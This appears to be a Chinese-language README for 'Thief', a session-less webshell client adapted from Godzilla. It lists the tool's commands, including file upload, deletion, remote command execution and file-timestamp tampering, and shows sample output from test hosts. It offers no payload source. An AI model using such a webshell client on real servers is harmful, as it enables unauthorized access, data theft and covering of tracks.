### Thief - A light webshell not use session

### 应用场景
在渗透测试中，无论是Godzilla还是AntSward，在通信时都会涉及到session，本身是一个很好的姿势，但是，在有些实际情况中，会遇到测试目标根本不通过Session通信的情况，脚本解析时根本不下发session，所以就copy了大部分Godzilla中的代码，结合AI凑出了这个工具，这也是为啥叫Thief的原因

### 为什么不二开Godzilla?
理由同上，反编译时发现Godzilla的代码通信中很多地方都涉及到了session，如果改需要大改，代码能力有限，所以选择 script joker 最喜欢的python重新编写。

### 测试环境
运行环境
```
python3.9
pip install prompt-toolkit requests pycryptodome
```
shell测试环境
```
php7
java jsp class 编译于 jdk 1.8.251
aspx dll 编译于 .net2.0
```

### 功能使用
运行主文件即可
```
python3 main.py

Thief - A light webshell powered by Al0neme.
Type 'help' for commands.
> help
Available commands:
  add       - Add new webshell
  list      - List all webshell
  generate  - Generate webshell
  remove    - Remove webshell
  use       - Enter webshell
  help      - Show help
  exit      - Exit program
```

webshell相关命令
```
> list
-----------------------------------------------------------------------
id        type  url                                   pass  key  header
-----------------------------------------------------------------------
uzqkcznf  aspx  http://192.168.16.129/demo.aspx       pass  key
x453a7j4  jsp   http://192.168.16.129:8080/shell.jsp  pass  key
oowbjdto  php   http://192.168.16.129:8082/shell.php  pass  key
> use oowbjdto
Starting enter: oowbjdto
Entered context: oowbjdto
oowbjdto > help
Available commands:
  add          - Add new webshell
  list         - List all webshell
  generate     - Generate webshell
  remove       - Remove webshell
  use          - Enter webshell
  info         - Get webshell basic info
  help         - Show this help
  back         - Return to main menu
  ls           - List dir or file on webshell
  cat          - Cat file on webshell
  cp           - Copy file on webshell
  mv           - Move file on webshell
  upload       - Upload local file to webshell
  rm           - Delete file on webshell
  execute      - Execute command on webshell
  settime      - Set file time on webshell
  exit         - Exit program
```

- 列目录
```
oowbjdto > ls C:/Users/admin/Desktop/Temp/httpdemo
Directory: C:/Users/admin/Desktop/Temp/httpdemo\
Total Items: 12
-----------------------------------------------------------
Name                  Size  Modified             Type  Attr
-----------------------------------------------------------
222.ubu                 85  2026-01-08 15:27:48  FILE  RW-
aaa.php              1,563  2025-10-19 12:50:05  FILE  RW-
aass.php             4,292  2026-01-04 13:34:17  FILE  RW-
asdasd                  85  2025-10-12 18:06:47  FILE  RW-
index.html              40  2025-08-27 13:03:48  FILE  RW-
```

- 命令执行
```
oowbjdto > execute whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                          State
============================= ==================================== ========
SeShutdownPrivilege           Shut down the system                 Disabled
SeChangeNotifyPrivilege       Bypass traverse checking             Enabled
SeUndockPrivilege             Remove computer from docking station Disabled
SeIncreaseWorkingSetPrivilege Increase a process working set       Disabled
SeTimeZonePrivilege           Change the time zone                 Disabled
```


### 一些bug
本身就是AI + 想到啥敲啥凑出来的，可能bug多，比如反斜杠，比如管道符等等，但是用在前期信息探测勉强够用了，不想再折腾了（又不是不能用0.0 ....）

### 新的功能?
本工具初衷是为了不通过session进行webshell通信，只写了一些基本的功能，代码结构其实比较简单，你可以自己二次开发

### 安全声明
本工具仅用于安全学习，且勿用于非法渗透测试。